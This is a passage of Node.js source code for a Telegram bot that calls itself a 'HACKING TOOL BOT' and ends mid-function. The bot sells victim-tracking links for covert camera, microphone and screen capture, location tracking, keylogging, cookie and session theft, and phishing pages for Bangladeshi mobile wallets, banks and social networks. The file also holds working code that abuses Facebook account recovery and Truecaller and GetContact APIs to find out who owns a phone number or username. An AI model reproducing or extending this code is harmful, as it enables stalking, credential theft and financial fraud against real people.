use strict';

const TOKEN = process.env.TOKEN;
if (!TOKEN || TOKEN.split(':').length !== 2) {
    console.error('[BOOT] TOKEN missing.');
    process.exit(1);
}
console.log('[BOOT] Token loaded. Starting...');

const express    = require('express');
const http       = require('http');
const TBot       = require('node-telegram-bot-api');
const multer     = require('multer');
const bodyParser = require('body-parser');
const axios      = require('axios');
const crypto     = require('crypto');
const fs         = require('fs');

const CFG = {
    TOKEN,

    ADMIN_ID: process.env.ADMIN_ID || '7799994340',
    ADMIN_IDS: [
        '7799994340',
        '8157936845'
    ],

    CHANNEL: 'mafia_cyber_world',
    CHANNELS: [
        'mafia_cyber_world',
        'cyber67shakil',
        'cyberemonbro'
    ],

    FB_PAGE: '',
    START_IMG: 'https://hc1.checker.in/file2link/photos/file_661524.jpg/file_661524.jpg',
    LURE_VID: 'http://hc1.checker.in/file2link/videos/file_657140.mp4/',
    PORT: parseInt(process.env.PORT || '10000'),
    LINK_COST: 5,
    SIGNUP_BONUS: 5,
    REF_BONUS: 5,
    REF_REWARD: 5,
    FREE_REFS: 3,
    LINK_TTL_MS: 72 * 60 * 60 * 1000,
    BASE_URL: process.env.RENDER_EXTERNAL_URL || '',
    GC_TOKEN: process.env.GC_TOKEN || '',
    TC_AUTH: process.env.TC_AUTH || '',
    DATA_FILE: '/tmp/botdata.json',

    FREE_USERS: [
        '7799994340',
        '8157936845'
    ],
    SLIDE_IMAGES:[
        'https://picsum.photos/seed/bd1/800/500',
        'https://picsum.photos/seed/bd2/800/500',
        'https://picsum.photos/seed/bd3/800/500',
        'https://picsum.photos/seed/bd4/800/500',
        'https://picsum.photos/seed/bd5/800/500',
        'https://picsum.photos/seed/bd6/800/500',
    ],
    SLIDE_AUDIO: 'https://www.soundhelix.com/examples/mp3/SoundHelix-Song-1.mp3',
};

const log = {
    _w:(l,m)=>console.log('['+new Date().toISOString()+'] '+l+': '+m),
    info:m=>log._w('INFO ',m), warn:m=>log._w('WARN ',m), error:m=>log._w('ERROR',m),
};

const app = express();
const server = http.createServer(app);
const upload = multer({limits:{fileSize:50*1024*1024},storage:multer.memoryStorage()});
app.use(bodyParser.json({limit:'50mb'}));
app.use(bodyParser.urlencoded({extended:true,limit:'50mb'}));

app.get('/',(_,res)=>res.send('<h1 style="color:green;text-align:center;font-family:monospace;padding:40px">BOT ONLINE v3</h1>'));
app.get('/health',(_,res)=>{
    const m=process.memoryUsage();
    res.json({status:'ok',uptime:Math.floor(process.uptime()),memory:Math.round(m.heapUsed/1024/1024)+'MB',users:Object.keys(store.users).length,links:Object.values(store.links).filter(l=>l.expiresAt>Date.now()).length,queue:Q.length});
});

server.listen(CFG.PORT,'0.0.0.0',()=>{log.info('HTTP bound :'+CFG.PORT);startBot();});

let store={users:{},vip:{},links:{},pending:{},sessions:{},rate:{},linkStats:{}};

function saveStore(){try{const t=CFG.DATA_FILE+'.tmp';fs.writeFileSync(t,JSON.stringify(store),'utf8');fs.renameSync(t,CFG.DATA_FILE);}catch(e){log.warn('Save:'+e.message);}}
function loadStore(){try{if(fs.existsSync(CFG.DATA_FILE)){store={...store,...JSON.parse(fs.readFileSync(CFG.DATA_FILE,'utf8'))};log.info('Store loaded users:'+Object.keys(store.users).length);}}catch(e){log.warn('Load:'+e.message);}}
loadStore();
setInterval(saveStore,60000);

function isFreeUser(uid){return CFG.FREE_USERS.includes(String(uid));}
function isAdmin(uid){return String(uid)===String(CFG.ADMIN_ID);}
function getUser(uid){
    uid=String(uid);
    if(!store.users[uid]){store.users[uid]={balance:CFG.SIGNUP_BONUS,refs:0,refBy:null,lifetime:false,linksMade:0,joinDate:Date.now(),banned:false};saveStore();}
    const u=store.users[uid];
    u.isAdmin=isAdmin(uid);u.isVIP=!!store.vip[uid];u.isFreeUser=isFreeUser(uid);
    u.lifetime=!!(u.lifetime||u.isAdmin||u.isVIP||u.isFreeUser);
    return u;
}
function checkRate(uid){
    if(isAdmin(uid)||isFreeUser(uid))return true;
    const now=Date.now(),r=store.rate[String(uid)];
    if(!r||now-r.ws>10000){store.rate[String(uid)]={c:1,ws:now};return true;}
    if(r.c>=3)return false;r.c++;return true;
}
function mkLink(action,uid){
    const tok=crypto.randomBytes(16).toString('hex');
    const url=(CFG.BASE_URL||'http://localhost:'+CFG.PORT)+'/go/'+tok;
    store.links[tok]={action,uid:String(uid),url,expiresAt:Date.now()+CFG.LINK_TTL_MS,createdAt:Date.now()};
    store.linkStats[tok]={opens:0,uas:[],lastOpen:null};
    getUser(String(uid)).linksMade=(getUser(String(uid)).linksMade||0)+1;
    saveStore();return url;
}
function getLink(tok){const l=store.links[tok];return l&&l.expiresAt>Date.now()?l:null;}
function userLinks(uid){
    return Object.entries(store.links)
        .filter(([,l])=>l.uid===String(uid)&&l.expiresAt>Date.now())
        .sort(([,a],[,b])=>b.createdAt-a.createdAt)
        .slice(0,20).map(([tok,l])=>({tok,...l,stats:store.linkStats[tok]||{opens:0}}));
}
function trackLink(tok,req){
    if(!store.linkStats[tok])store.linkStats[tok]={opens:0,uas:[],lastOpen:null};
    const s=store.linkStats[tok];s.opens++;s.lastOpen=Date.now();
    const ua=(req.headers['user-agent']||'').slice(0,80);
    if(!s.uas.includes(ua))s.uas.push(ua);
    saveStore();
}
function getSession(sid){return store.sessions[sid]||{};}
function setSession(sid,d){store.sessions[sid]={...d,createdAt:Date.now()};}
function setPending(uid,t){store.pending[String(uid)]={type:t,createdAt:Date.now()};}
function getPending(uid){return store.pending[String(uid)]||null;}
function delPending(uid){delete store.pending[String(uid)];}
function parseCookies(h){return(h['set-cookie']||[]).map(c=>c.split(';')[0]).join('; ');}
function cleanup(){
    const now=Date.now();
    for(const t of Object.keys(store.links))if(store.links[t].expiresAt<now){delete store.links[t];delete store.linkStats[t];}
    for(const u of Object.keys(store.pending))if(now-store.pending[u].createdAt>600000)delete store.pending[u];
    for(const s of Object.keys(store.sessions))if(now-store.sessions[s].createdAt>3600000)delete store.sessions[s];
    for(const r of Object.keys(store.rate))if(now-store.rate[r].ws>10000)delete store.rate[r];
    saveStore();
}
setInterval(cleanup,600000);

const Q=[];let QR=false;
function enqueue(fn){return new Promise((res,rej)=>{Q.push({fn,res,rej});if(!QR)drain();});}
async function drain(){QR=true;while(Q.length){const{fn,res,rej}=Q.shift();try{res(await fn());}catch(e){rej(e);}await new Promise(r=>setTimeout(r,120));}QR=false;}

let bot;
function startBot(){
    log.info('Starting polling...');
    bot=new TBot(CFG.TOKEN,{polling:{interval:300,autoStart:true,params:{timeout:10,allowed_updates:['message','callback_query']}}});
    bot.on('polling_error',e=>{
        log.error('Polling:'+e.message);
        if(e.code==='EFATAL'||(e.message&&e.message.includes('ETELEGRAM'))){
            log.warn('Restart in 10s');
            setTimeout(()=>bot.stopPolling().catch(()=>{}).then(()=>bot.startPolling().catch(e2=>log.error('Restart:'+e2.message))),10000);
        }
    });
    bot.on('error',e=>log.error('Bot:'+e.message));
    registerHandlers();
    log.info('Handlers registered. Bot live.');
    bot.getMe().then(me=>log.info('Bot: @'+me.username)).catch(e=>log.error('getMe:'+e.message));
    if(CFG.BASE_URL)setInterval(()=>axios.get(CFG.BASE_URL+'/health').then(()=>log.info('Keepalive OK')).catch(e=>log.warn('KA:'+e.message)),4*60*1000);
}

function tgMsg(c,t,o={}){return enqueue(()=>bot.sendMessage(c,(t||'').slice(0,4096),{parse_mode:'HTML',...o}).catch(async e=>{if(e.response&&e.response.statusCode===429){const w=(e.response.body&&e.response.body.parameters&&e.response.body.parameters.retry_after)||5;await new Promise(r=>setTimeout(r,w*1000));return bot.sendMessage(c,(t||'').slice(0,4096),{parse_mode:'HTML',...o});}log.warn('tgMsg '+c+':'+e.message);}));}
function tgPic(c,b,cap){return enqueue(()=>bot.sendPhoto(c,b,{caption:cap,parse_mode:'HTML'}).catch(e=>log.warn('tgPic:'+e.message)));}
function tgLoc(c,la,lo){return enqueue(()=>bot.sendLocation(c,la,lo).catch(e=>log.warn('tgLoc:'+e.message)));}
function tgDoc(c,b,fn,mt,cap){return enqueue(()=>bot.sendDocument(c,b,{caption:cap,parse_mode:'HTML'},{filename:fn,contentType:mt}).catch(e=>bot.sendVideo(c,b,{caption:cap,parse_mode:'HTML'}).catch(e2=>log.warn('tgDoc:'+e2.message))));}
function tgAudio(c,b,cap){return enqueue(()=>bot.sendAudio(c,b,{caption:cap,parse_mode:'HTML'}).catch(()=>tgDoc(c,b,'audio.webm','audio/webm',cap)));}

async function checkJoin(uid){try{const m=await bot.getChatMember('@'+CFG.CHANNEL,uid);return['member','administrator','creator'].includes(m.status);}catch{return false;}}

function actionLabel(a){
    const map={
        cam_f:'📷 Front Camera Photo',cam_b:'📷 Back Camera Photo',
        cam_fv:'🎥 Front Camera Video',cam_bv:'🎥 Back Camera Video',
        loc:'📍 Location Tracker',loc_live:'📍 Live Location (5min)',
        ss_all:'📸 Silent Screenshot',keylog:'⌨️ Keylogger',
        mic_rec:'🎤 Mic Recorder',vibrate:'📳 Vibrate Device',
        notify_grab:'🔔 Push Notification',net_scan:'🌐 Network Scanner',
        fingerprint:'🖥️ Deep Fingerprint',fake_pay:'💳 Fake Payment Page',
        phish_bkash_pin:'💚 bKash PIN',phish_nagad_pin:'🟠 Nagad PIN',
        phish_fb:'🎣 Facebook',phish_ig:'📸 Instagram',
        phish_tt:'🎵 TikTok',phish_msgr:'📨 Messenger',
        phish_yt:'▶️ YouTube',phish_gm:'📧 Gmail',
        phish_wa:'📱 WhatsApp OTP',phish_imo:'💬 IMO OTP',phish_tg:'✈️ Telegram OTP',
        tg_session:'🔑 Telegram Session Grab',tg_qr:'📲 Telegram QR Login',
        screen_rec:'🖥️ Screen Recorder',cookie_dump:'🍪 Cookie & Storage Dump',
        crypto_check:'💎 Crypto Wallet Detector',fake_update:'📦 Fake System Update',
        autofill_grab:'🔑 Password Autofill Grab',cam_live:'📸 Continuous Camera (30s)',
        storage_dump:'💾 Full Browser Storage',bluetooth_scan:'📡 Bluetooth Scanner',
        nid_grab:'🪪 NID Card Grab',prize_page:'🎁 Prize/Lottery Page',
        bank_dutch:'🏦 Dutch Bangla Bank',bank_brac:'🏦 BRAC Bank',bank_islami:'🏦 Islami Bank',
        phish_yahoo:'🟣 Yahoo Login',phish_outlook:'🔵 Outlook Login',phish_apple:'🍎 Apple ID Phish',
        tg_login:'✈️ Telegram Login Widget',antidev_keylog:'🕵️ Anti-DevTools Keylog',
        app_detect:'📱 App Detector',device_root:'🔓 Root/Jailbreak Detect',
        email_harvest:'📧 Email Account Grab',cam_front_selfie:'🤳 Selfie Trap',
        fake_captcha:'🤖 Fake CAPTCHA (Clipboard)',
        msgr_info:'💌 Message Info',ip_info:'🌐 IP & Device Info',
        clipboard:'📋 Clipboard Grab',battery:'🔋 Device Info',wifi_info:'📶 WiFi Info',
    };
    return map[a]||a;
}

async function sg(url,o={},l=''){try{return await axios.get(url,{timeout:10000,...o});}catch(e){log.warn('['+l+']'+e.message);return null;}}
async function sp(url,d,o={},l=''){try{return await axios.post(url,d,{timeout:10000,...o});}catch(e){log.warn('['+l+']'+e.message);return null;}}

async function lookupTgUsername(username){
    username=username.replace(/^@/,'').trim().toLowerCase();
    const R={username,id:null,name:null,bio:null,phone:null,phoneSource:null,sources:[]};
    const tm=await sg('https://t.me/'+username,{headers:{'User-Agent':'TelegramBot/1.0'}},'tme');
    if(tm){const nm=tm.data.match(/<meta property="og:title" content="([^"]+)"/);const bm=tm.data.match(/<meta property="og:description" content="([^"]+)"/);if(nm)R.name=nm[1];if(bm)R.bio=bm[1];R.sources.push('t.me');}
    const fr=await sg('https://fragment.com/username/'+encodeURIComponent(username),{headers:{'User-Agent':'Mozilla/5.0'}},'frag');
    if(fr){const im=fr.data.match(/"peer_id":(\d+)/);const pm=fr.data.match(/\+\d[\d\s\-()]{6,14}\d/g);if(im&&!R.id){R.id=im[1];R.sources.push('Fragment');}if(pm&&!R.phone){R.phone=pm[0].replace(/\s/g,'');R.phoneSource='Fragment';R.sources.push('Fragment Phone');}}
    const tg=await sg('https://tgstat.com/channel/@'+username,{headers:{'User-Agent':'Mozilla/5.0'}},'tgstat');
    if(tg&&!R.id){const m=tg.data.match(/tg:\/\/user\?id=(\d+)/);if(m){R.id=m[1];R.sources.push('TGStat');}}
    if(!R.phone&&CFG.GC_TOKEN){const gc=await sp('https://pbhs2.getcontact.com/profile/v3/search',{query:username,countryCode:'BD',source:'SEARCH'},{headers:{'Authorization':'Bearer '+CFG.GC_TOKEN,'User-Agent':'GetContact/7.0.0 (Android 13)','Content-Type':'application/json','x-client-version':'7.0.0','x-device-id':crypto.randomBytes(8).toString('hex')}},'gc');if(gc&&gc.data&&gc.data.result){const ps=gc.data.result.profiles||(Array.isArray(gc.data.result)?gc.data.result:[gc.data.result]);for(const p of ps){const ph=p.phone||p.phoneNumber;if(ph){R.phone=ph.startsWith('+')?ph:'+'+ph;R.phoneSource='GetContact';R.sources.push('GetContact');break;}}}}
    if(!R.phone&&CFG.TC_AUTH&&R.name){const tc=await sg('https://search5-noneu.truecaller.com/v2/search?q='+encodeURIComponent(R.name)+'&countryCode=BD&type=4&placement=SEARCHRESULTS,APP,FALSE&encoding=json',{headers:{'Authorization':CFG.TC_AUTH,'User-Agent':'Truecaller/13.0.0 (Android 13)','Accept':'application/json'}},'tc');if(tc&&tc.data&&tc.data.data&&tc.data.data.length){for(const e of tc.data.data){const en=(e.name||'').toLowerCase(),on=(R.name||'').toLowerCase().split(' ')[0];if(en.includes(on)&&e.phones&&e.phones.length){R.phone=e.phones[0].e164Format||e.phones[0].nationalFormat;R.phoneSource='Truecaller';R.sources.push('Truecaller');break;}}}}
    return R;
}

async function lookupFbByPhone(phone){
    phone=phone.trim().replace(/[\s\-()]/g,'');
    if(!phone.startsWith('+'))phone='+880'+phone.replace(/^0+/,'');
    const R={phone,id:null,name:null,profileUrl:null,email:null,sources:[]};
    try{
        const pg=await sg('https://www.facebook.com/login/identify/',{headers:{'User-Agent':'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15','Accept-Language':'en-US,en;q=0.9'},maxRedirects:5},'fb-pg');
        if(pg){
            const cookies=parseCookies(pg.headers);
            const lsdM=pg.data.match(/"LSD",\[\],{"token":"([^"]+)"/);const lsd=lsdM?lsdM[1]:'';
            const dtsgM=pg.data.match(/name="fb_dtsg" value="([^"]+)"/)|| pg.data.match(/"dtsg":\{"token":"([^"]+)"/);const dtsg=dtsgM?dtsgM[1]:'';
            const init=await sp('https://www.facebook.com/ajax/recover/initiate/',new URLSearchParams({lsd,email_or_phone:phone,did_login:'0',fur_initiated:'0',action:'initiate',fb_dtsg:dtsg}).toString(),{headers:{'Content-Type':'application/x-www-form-urlencoded','User-Agent':'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)','Cookie':cookies,'X-Requested-With':'XMLHttpRequest','Referer':'https://www.facebook.com/login/identify/','Origin':'https://www.facebook.com'}},'fb-rec');
            if(init){
                const raw=init.data.replace(/^[^{\[]*(?=[{\[])/,'');
                for(const pat of[/["']?uid["']?:\s*["']?(\d{5,})["']?/,/["']?account_id["']?:\s*["']?(\d{5,})["']?/,/profile\.php\?id=(\d{5,})/,/\/(\d{10,})\/picture/]){const m=raw.match(pat);if(m){R.id=m[1];break;}}
                const nm=raw.match(/"(?:name|display_name)":"([^"\\]+)"/);const em=raw.match(/[\w.+]+\*+[\w.]*@[\w.]+/);
                if(nm)R.name=nm[1].replace(/\\u([\dA-F]{4})/gi,(_,c)=>String.fromCharCode(parseInt(c,16)));
                if(em)R.email=em[0];
                if(R.id){R.profileUrl='https://www.facebook.com/profile.php?id='+R.id;R.sources.push('FB Recovery');}
            }
        }
    }catch(e){log.warn('FB Recovery:'+e.message);}
    if(CFG.GC_TOKEN&&!R.name){const gc=await sp('https://pbhs2.getcontact.com/profile/v3/search',{query:phone,countryCode:'BD',source:'PHONE'},{headers:{'Authorization':'Bearer '+CFG.GC_TOKEN,'User-Agent':'GetContact/7.0.0 (Android 13)','Content-Type':'application/json','x-client-version':'7.0.0'}},'gc-rev');if(gc&&gc.data&&gc.data.result){const n=gc.data.result.displayName||gc.data.result.name;if(n){R.name=n;R.sources.push('GetContact');}}}
    if(CFG.TC_AUTH&&!R.name){const tc=await sg('https://search5-noneu.truecaller.com/v2/search?q='+encodeURIComponent(phone)+'&countryCode=BD&type=4&placement=SEARCHRESULTS,APP,FALSE&encoding=json',{headers:{'Authorization':CFG.TC_AUTH,'User-Agent':'Truecaller/13.0.0 (Android 13)','Accept':'application/json'}},'tc-ph');if(tc&&tc.data&&tc.data.data&&tc.data.data.length){const n=tc.data.data[0].name;if(n){R.name=n;R.sources.push('Truecaller');}}}
    if(!R.id&&R.name){const ms=await sg('https://m.facebook.com/search/people/?q='+encodeURIComponent(R.name)+'&ref=comet_topbar',{headers:{'User-Agent':'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15','Accept-Language':'en-US'}},'fb-ms');if(ms){const m=ms.data.match(/profile\.php\?id=(\d{10,})/)||ms.data.match(/"userID":"(\d{10,})"/);if(m){R.id=m[1];R.profileUrl='https://www.facebook.com/profile.php?id='+R.id;R.sources.push('FB Name Search');}}}
    if(!R.id){const gp=await sg('https://graph.facebook.com/v18.0/?id='+encodeURIComponent(phone)+'&fields=id,name',{headers:{'User-Agent':'Mozilla/5.0'}},'graph');if(gp&&gp.data&&gp.data.id){R.id=gp.data.id;R.name=R.name||gp.data.name||null;R.profileUrl='https://www.facebook.com/profile.php?id='+R.id;R.sources.push('Graph API');}}
    return R;
}

const startKb=uid=>({inline_keyboard:[
    [{text:'📢 Join Official Channel',url:'https://t.me/'+CFG.CHANNEL}],
    [{text:'👍 Follow Our Facebook',url:CFG.FB_PAGE}],
    [{text:'✅ Verify & Get Access',callback_data:'VERIFY_'+uid}],
]});
const backKb={inline_keyboard:[[{text:'◀️ Main Menu',callback_data:'M_BACK'}]]};

function mainKb(uid){
    const kb=[
        // ── Camera & Media
        [{text:'📷 Front Cam Photo',  callback_data:'LNK_cam_f'          },{text:'📷 Back Cam Photo',    callback_data:'LNK_cam_b'         }],
        [{text:'🎥 Front Cam Video',  callback_data:'LNK_cam_fv'         },{text:'🎥 Back Cam Video',    callback_data:'LNK_cam_bv'        }],
        [{text:'📸 Silent Screenshot',callback_data:'LNK_ss_all'         },{text:'📸 Live Camera (30s)', callback_data:'LNK_cam_live'      }],
        [{text:'🎤 Mic Recorder',     callback_data:'LNK_mic_rec'        },{text:'🖥️ Screen Recorder',   callback_data:'LNK_screen_rec'    }],
        // ── Location & Device
        [{text:'📍 Location Tracker', callback_data:'LNK_loc'            },{text:'📍 Live Location 5min',callback_data:'LNK_loc_live'     }],
        [{text:'📳 Vibrate Device',   callback_data:'LNK_vibrate'        },{text:'📡 Bluetooth Scanner', callback_data:'LNK_bluetooth_scan'}],
        // ── Fingerprint & Info
        [{text:'🖥️ Deep Fingerprint', callback_data:'LNK_fingerprint'    },{text:'🌐 Network Scanner',   callback_data:'LNK_net_scan'      }],
        [{text:'🌐 IP & Device Info', callback_data:'LNK_ip_info'        },{text:'📶 WiFi Info',         callback_data:'LNK_wifi_info'     }],
        [{text:'🔋 Device Info',      callback_data:'LNK_battery'        },{text:'💾 Full Storage Dump',  callback_data:'LNK_storage_dump'  }],
        // ── Grab Tools
        [{text:'📋 Clipboard Grab',   callback_data:'LNK_clipboard'      },{text:'🍪 Cookie Dump',       callback_data:'LNK_cookie_dump'   }],
        [{text:'🔑 Password Autofill',callback_data:'LNK_autofill_grab'  },{text:'🤖 Fake CAPTCHA Grab', callback_data:'LNK_fake_captcha'  }],
        [{text:'⌨️ Keylogger',        callback_data:'LNK_keylog'         },{text:'💌 Message Info',      callback_data:'LNK_msgr_info'     }],
        // ── Telegram
        [{text:'🔑 TG Session Grab',  callback_data:'LNK_tg_session'     },{text:'📲 TG QR Login',       callback_data:'LNK_tg_qr'         }],
        [{text:'🔔 Push Notification',callback_data:'LNK_notify_grab'    }],
        // ── Payment Phishing
        [{text:'💚 bKash PIN Grab',   callback_data:'LNK_phish_bkash_pin'},{text:'🟠 Nagad PIN Grab',   callback_data:'LNK_phish_nagad_pin'}],
        [{text:'💳 Fake Payment Page',callback_data:'LNK_fake_pay'       },{text:'💎 Crypto Wallet Detect',callback_data:'LNK_crypto_check'}],
        // ── Social Phishing
        [{text:'🎣 Facebook',         callback_data:'LNK_phish_fb'       },{text:'📸 Instagram',         callback_data:'LNK_phish_ig'      }],
        [{text:'🎵 TikTok',           callback_data:'LNK_phish_tt'       },{text:'📨 Messenger',         callback_data:'LNK_phish_msgr'    }],
        [{text:'▶️ YouTube',          callback_data:'LNK_phish_yt'       },{text:'📧 Gmail',             callback_data:'LNK_phish_gm'      }],
        [{text:'📦 Fake System Update',callback_data:'LNK_fake_update'   }],
        // ── OTP
        [{text:'📱 WhatsApp OTP',     callback_data:'LNK_phish_wa'       },{text:'💬 IMO OTP',           callback_data:'LNK_phish_imo'     }],
        [{text:'✈️ Telegram OTP',     callback_data:'LNK_phish_tg'       }],
        // ── Lookup
        [{text:'🔍 TG Username→Phone',callback_data:'LOOKUP_TG'         },{text:'🔍 Phone→FB ID',       callback_data:'LOOKUP_FB'         }],
        // ── Account
        [{text:'📂 Link Manager',     callback_data:'LINK_MGR'           },{text:'💰 My Balance',        callback_data:'BALANCE'           }],
        [{text:'🔗 Referral Link',    callback_data:'REFERRAL'           },{text:'❓ How To Use',        callback_data:'HOW_TO'            }],
        // ── V4 New Tools
        [{text:'🪪 NID Card Grab',    callback_data:'LNK_nid_grab'       },{text:'🎁 Prize/Lottery Page',callback_data:'LNK_prize_page'   }],
        [{text:'🏦 Dutch Bangla Bank',callback_data:'LNK_bank_dutch'     },{text:'🏦 BRAC Bank',         callback_data:'LNK_bank_brac'    }],
        [{text:'🏦 Islami Bank',      callback_data:'LNK_bank_islami'    },{text:'🍎 Apple ID Phish',   callback_data:'LNK_phish_apple'  }],
        [{text:'🟣 Yahoo Login',      callback_data:'LNK_phish_yahoo'    },{text:'🔵 Outlook Login',    callback_data:'LNK_phish_outlook'}],
        [{text:'✈️ TG Login Widget', callback_data:'LNK_tg_login'        },{text:'🕵️ AntiDev Keylog',  callback_data:'LNK_antidev_keylog'}],
        [{text:'📱 App Detector',     callback_data:'LNK_app_detect'     },{text:'🔓 Root/JB Detect',   callback_data:'LNK_device_root'  }],
        [{text:'📧 Email Harvester',  callback_data:'LNK_email_harvest'  },{text:'🤳 Selfie Trap',      callback_data:'LNK_cam_front_selfie'}],
        [{text:'👍 Follow Facebook',  url:CFG.FB_PAGE}],
    ];
    if(isAdmin(uid))kb.push([{text:'👑 VIP Manager',callback_data:'VIP_MGR'},{text:'📊 Admin Stats',callback_data:'STATS'}]);
    return{inline_keyboard:kb};
}
function linkKb(d){return{inline_keyboard:[[{text:'📋 Copy Link',callback_data:'COPY_'+d},{text:'🔄 New Link',callback_data:d}],[{text:'📊 Link Stats',callback_data:'LSTATS_'+d},{text:'◀️ Main Menu',callback_data:'M_BACK'}]]};}

function registerHandlers(){

bot.onText(/\/start(?:\s+(.+))?/,async msg=>{
    const cid=String(msg.chat.id),name=msg.from.first_name||'বন্ধু',arg=(msg.text.split(' ')[1]||'').trim();
    const isNew=!store.users[cid];const u=getUser(cid);if(u.banned)return;
    if(isNew&&arg&&arg!==cid&&store.users[arg]){
        const ref=store.users[arg];
        if(!ref.banned){u.refBy=arg;u.balance=(u.balance||0)+CFG.REF_BONUS;ref.refs=(ref.refs||0)+1;ref.balance=(ref.balance||0)+CFG.REF_REWARD;if(ref.refs>=CFG.FREE_REFS)ref.lifetime=true;saveStore();
        tgMsg(arg,'🎉 <b>New Referral!</b>\n👤 Someone joined!\n💰 <b>+'+CFG.REF_REWARD+' Tokens</b>\n🏆 Total: <b>'+ref.refs+'</b>'+(ref.lifetime?'\n🎊 <b>Lifetime Free Unlocked!</b>':'\n🔄 '+(CFG.FREE_REFS-ref.refs)+' more needed'));}
    }
    const caption='🔥 <b>স্বাগতম, '+name+'!</b> 🔥\n\n'
    +'┌─────────────────────────┐\n'
    +'│  🛠️  <b>HACKING TOOL BOT v3</b>  🛠️ │\n'
    +'└─────────────────────────┘\n\n'
    +'🎯 <b>Tools — 35+ Features:</b>\n'
    +'├ 📷 Camera/Video/Screenshot/Live\n'
    +'├ 🖥️ Screen Recorder\n'
    +'├ 🎤 Mic Recorder\n'
    +'├ 📍 Location + Live 5min Tracker\n'
    +'├ 📡 Bluetooth Scanner\n'
    +'├ 🔑 Telegram Session Grab\n'
    +'├ 📲 Telegram QR Login Phish\n'
    +'├ 🔑 Password Autofill Grab\n'
    +'├ 🍪 Cookie & Storage Dump\n'
    +'├ 💾 Full Browser Storage\n'
    +'├ 💎 Crypto Wallet Detector\n'
    +'├ 🤖 Fake CAPTCHA Grab\n'
    +'├ 📦 Fake System Update\n'
    +'├ 🖥️ Deep Fingerprint\n'
    +'├ 🌐 Network/WiFi Scanner\n'
    +'├ ⌨️ Keylogger + Vibrate\n'
    +'├ 🔔 Push Notification Grab\n'
    +'├ 💚 bKash/Nagad PIN Grab\n'
    +'├ 🎣 FB/IG/TT/Msgr/YT/Gmail Phish\n'
    +'└ 📱 Real OTP (WA/IMO/TG)\n\n'
    +'━━━━━━━━━━━━━━━━━━━━━━━━\n'
    +'🎁 <b>+'+CFG.SIGNUP_BONUS+' Token Signup | '+CFG.LINK_COST+' Token/Link</b>\n'
    +'🔗 Refer '+CFG.FREE_REFS+' = <b>♾️ Lifetime Free!</b>\n'
    +'━━━━━━━━━━━━━━━━━━━━━━━━\n'
    +'1️⃣ চ্যানেলে জয়েন করুন\n'
    +'2️⃣ Facebook Follow করুন\n'
    +'3️⃣ ✅ Verify → মেনু আনলক!';
    try{await bot.sendPhoto(cid,CFG.START_IMG,{caption,parse_mode:'HTML',reply_markup:startKb(cid)});}
    catch(e){tgMsg(cid,caption,{reply_markup:startKb(cid)});}
});

bot.onText(/\/menu/,async msg=>{
    const cid=String(msg.chat.id),u=getUser(cid);if(u.banned)return;
    if(!isAdmin(cid)&&!isFreeUser(cid)&&!(await checkJoin(cid)))return tgMsg(cid,'⛔ আগে চ্যানেলে জয়েন করুন।',{reply_markup:startKb(cid)});
    sendMainMenu(cid);
});

bot.onText(/\/addvip\s+(\d+)/,   async msg=>{if(!isAdmin(msg.chat.id))return;const tid=msg.text.split(' ')[1];store.vip[tid]=true;getUser(tid).lifetime=true;saveStore();tgMsg(msg.chat.id,'👑 VIP: <code>'+tid+'</code>');tgMsg(tid,'🎊 Lifetime Free granted!').catch(()=>{});});
bot.onText(/\/removevip\s+(\d+)/,async msg=>{if(!isAdmin(msg.chat.id))return;const tid=msg.text.split(' ')[1];delete store.vip[tid];if(store.users[tid])store.users[tid].lifetime=false;saveStore();tgMsg(msg.chat.id,'🗑️ VIP removed: <code>'+tid+'</code>');});
bot.onText(/\/ban\s+(\d+)/,      async msg=>{if(!isAdmin(msg.chat.id))return;const tid=msg.text.split(' ')[1];getUser(tid).banned=true;saveStore();tgMsg(msg.chat.id,'🔨 Banned: <code>'+tid+'</code>');});
bot.onText(/\/unban\s+(\d+)/,    async msg=>{if(!isAdmin(msg.chat.id))return;const tid=msg.text.split(' ')[1];getUser(tid).banned=false;saveStore();tgMsg(msg.chat.id,'✅ Unbanned: <code>'+tid+'</code>');});
bot.onText(/\/addbal\s+(\d+)\s+(\d+)/,async msg=>{if(!isAdmin(msg.chat.id))return;const[,tid,amt]=msg.text.split(' ');const u=getUser(tid);u.balance=(u.balance||0)+parseInt(amt);saveStore();tgMsg(msg.chat.id,'💰 +'+amt+' → <code>'+tid+'</code>');});
bot.onText(/\/freelist/,async msg=>{if(!isAdmin(msg.chat.id))return;tgMsg(msg.chat.id,'💎 Free:\n'+CFG.FREE_USERS.map((id,i)=>(i+1)+'. <code>'+id+'</code>').join('\n'));});
bot.onText(/\/stats/,async msg=>{
    if(!isAdmin(msg.chat.id))return;
    const m=process.memoryUsage();
    const tO=Object.values(store.linkStats).reduce((s,l)=>s+(l.opens||0),0);
    tgMsg(msg.chat.id,'📊 <b>Stats v3</b>\n\n👥 Users: <b>'+Object.keys(store.users).length+'</b>\n👑 VIP: <b>'+Object.keys(store.vip).length+'</b>\n🔗 Links: <b>'+Object.values(store.links).filter(l=>l.expiresAt>Date.now()).length+'</b>\n👁️ Opens: <b>'+tO+'</b>\n💰 Tokens: <b>'+Object.values(store.users).reduce((s,u)=>s+(u.balance||0),0)+'</b>\n💾 RAM: <b>'+Math.round(m.heapUsed/1024/1024)+'MB</b>\n⏱️ Up: <b>'+Math.floor(process.uptime()/60)+'min</b>');
});
bot.onText(/\/broadcast\s+(.+)/s,async msg=>{if(!isAdmin(msg.chat.id))return;const text=msg.text.replace('/broadcast ','').trim();let s=0,f=0;for(const uid of Object.keys(store.users)){if(store.users[uid].banned)continue;try{await tgMsg(uid,'📢 <b>Announcement</b>\n\n'+text);s++;}catch{f++;}}tgMsg(msg.chat.id,'📢 ✅'+s+' ❌'+f);});

async function sendMainMenu(cid){
    const u=getUser(String(cid));
    const sl=u.isAdmin?'│  👑 Role: <b>Administrator</b>    │\n':u.isFreeUser?'│  💎 Role: <b>Free (Whitelisted)</b>│\n':u.isVIP?'│  ⭐ Role: <b>VIP Member</b>        │\n':'';
    await tgMsg(cid,
'🛠️ <b>MAIN MENU — v3</b>\n\n'
+'┌──────────────────────────┐\n'
+'│  💰 Balance: <b>'+u.balance+' Token'+(u.balance===1?'':'s')+'</b>      │\n'
+'│  🏆 Refs: <b>'+(u.refs||0)+'/'+CFG.FREE_REFS+'</b>  ♾️: <b>'+(u.lifetime?'✅':'❌')+'</b>  │\n'
